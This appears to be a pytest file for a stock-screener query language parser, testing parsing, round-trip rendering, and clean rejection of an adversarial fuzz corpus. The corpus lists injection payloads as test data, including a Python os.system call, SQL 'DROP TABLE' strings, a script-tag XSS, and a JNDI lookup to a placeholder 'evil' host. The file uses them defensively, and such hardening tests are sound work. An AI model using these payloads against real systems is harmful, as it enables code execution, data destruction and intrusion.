"""
Screener DSL (Prompt 17 Slice B) — parser, renderer, and a committed
adversarial fuzz corpus. CLAUDE.md Rule 3 is absolute for this module:
every case below either produces the exact structured dict
app/services/screener/query.py already validates, or raises
DslParseError cleanly. Never eval/exec, never a crash, never a hang,
never a RecursionError.

The RecursionError case specifically isn't hypothetical: an early
version of the parser checked its depth cap only when *building* a
group on the way back up the recursion, not before recursing further
in — meaning 500 real nested parens hit Python's own call-stack limit
before the guard ever ran, the exact failure mode query.py's own
module docstring describes engineering around. Found by running this
exact adversarial input for real, not assumed safe. Fixed by checking
depth before recursing (see dsl.py::_Parser._unary).
"""

from __future__ import annotations

import pytest

from app.services.screener.dsl import DslParseError, parse_dsl, render_dsl
from app.services.screener.query import parse_query


def test_the_plans_own_example_query_parses_and_validates() -> None:
    text = "Market Capitalization > 5000 AND Stock PE < 25 AND Return on Equity > 15"
    result = parse_dsl(text)
    query = parse_query(result)  # must not raise
    assert query.logic == "AND"
    assert len(query.conditions) == 3
    metrics = {c.metric for c in query.conditions}
    assert metrics == {"market_cap", "pe", "roe"}


def test_between_clause() -> None:
    result = parse_dsl("P/E between 10 and 25")
    assert result == {
        "type": "condition",
        "metric": "pe",
        "operator": "between",
        "value": [10.0, 25.0],
    }
    parse_query(result)  # must not raise


def test_between_combined_with_and_chain() -> None:
    result = parse_dsl("P/E BETWEEN 10 AND 25 AND ROE > 10")
    assert result["type"] == "group"
    assert result["logic"] == "AND"
    assert len(result["conditions"]) == 2
    assert result["conditions"][0]["operator"] == "between"
    parse_query(result)


def test_nested_group_with_parens() -> None:
    result = parse_dsl("(ROE > 15 OR ROCE > 15) AND Market Cap > 5000")
    assert result["type"] == "group"
    assert result["logic"] == "AND"
    assert result["conditions"][0]["type"] == "group"
    assert result["conditions"][0]["logic"] == "OR"
    parse_query(result)


def test_redundant_parens_around_a_single_condition_are_fine() -> None:
    result = parse_dsl("((((ROE > 15))))")
    assert result == {"type": "condition", "metric": "roe", "operator": "gt", "value": 15.0}


def test_case_insensitive_keywords_and_metric_names() -> None:
    result = parse_dsl("roe > 15 and roce > 10")
    assert result["logic"] == "AND"
    assert {c["metric"] for c in result["conditions"]} == {"roe", "roce"}


@pytest.mark.parametrize(
    "text",
    [
        '__import__("os").system("ls")',
        "1;DROP TABLE companies;--",
        "'; DROP TABLE users; --",
        "eval(ROE) > 15",
        "exec('import os')",
        "ROE > 15; import os",
        "Ｒ Ｏ Ｅ > 15",  # unicode fullwidth homoglyphs
        "ROE\x00 > 15",  # embedded null byte
        "ROE > 15 <script>alert(1)</script>",
        "UnknownMetricXYZ > 5",
        "${jndi:ldap://evil/a}",
        "ROE >",
        "",
        "   ",
        "ROE > 15 AND",
        "AND ROE > 15",
        "OR ROE > 15",
        "ROE > > 15",
        "ROE 15",
        "ROE > fifteen",
        "(ROE > 15",
        "ROE > 15)",
        "ROE between 10",
        "ROE between 10 and",
        "ROE between and 25",
    ],
)
def test_adversarial_corpus_rejected_cleanly(text: str) -> None:
    with pytest.raises(DslParseError):
        parse_dsl(text)


def test_500_deep_nested_parens_rejected_by_max_depth_not_a_recursion_error() -> None:
    # The exact case that caught the real depth-check-ordering bug
    # during development -- see this module's docstring.
    text = "(" * 500 + "ROE > 15" + ")" * 500
    with pytest.raises(DslParseError, match="max depth"):
        parse_dsl(text)


def test_50_flat_conditions_rejected_by_max_nodes() -> None:
    text = " AND ".join(["ROE > 15"] * 50)
    with pytest.raises(DslParseError, match="more than 40 nodes"):
        parse_dsl(text)


def test_in_bounds_nesting_is_accepted() -> None:
    # Well under MAX_DEPTH=8.
    result = parse_dsl("((ROE > 15 OR ROCE > 10) AND Market Cap > 1000)")
    parse_query(result)  # must not raise


def test_three_filter_round_trip_visual_to_dsl_to_visual_is_lossless() -> None:
    # Simulates the visual builder's own flat query shape (see
    # frontend/src/app/screener/page.tsx's ruleToCondition) round
    # tripping through DSL text and back to the same structured query.
    original_query = {
        "type": "group",
        "logic": "AND",
        "conditions": [
            {"type": "condition", "metric": "market_cap", "operator": "gt", "value": 5000.0},
            {"type": "condition", "metric": "pe", "operator": "lt", "value": 25.0},
            {"type": "condition", "metric": "roe", "operator": "gt", "value": 15.0},
        ],
    }
    dsl_text = render_dsl(original_query)
    reparsed = parse_dsl(dsl_text)
    assert reparsed == original_query


def test_render_then_parse_round_trip_for_between() -> None:
    original_query = {
        "type": "condition",
        "metric": "pe",
        "operator": "between",
        "value": [10.0, 25.0],
    }
    dsl_text = render_dsl(original_query)
    assert parse_dsl(dsl_text) == original_query


def test_render_then_parse_round_trip_for_nested_group() -> None:
    original_query = {
        "type": "group",
        "logic": "AND",
        "conditions": [
            {
                "type": "group",
                "logic": "OR",
                "conditions": [
                    {"type": "condition", "metric": "roe", "operator": "gt", "value": 15.0},
                    {"type": "condition", "metric": "roce", "operator": "gt", "value": 15.0},
                ],
            },
            {"type": "condition", "metric": "market_cap", "operator": "gt", "value": 5000.0},
        ],
    }
    dsl_text = render_dsl(original_query)
    assert parse_dsl(dsl_text) == original_query


def test_alias_table_only_references_real_metrics() -> None:
    # dsl.py's own _build_alias_index already raises at import time if
    # this isn't true -- this test exists so a future edit that breaks
    # it fails in the test suite with a clear name, not just "import
    # error somewhere."
    import app.services.screener.dsl as dsl_module

    assert len(dsl_module._ALIAS_INDEX) > 0
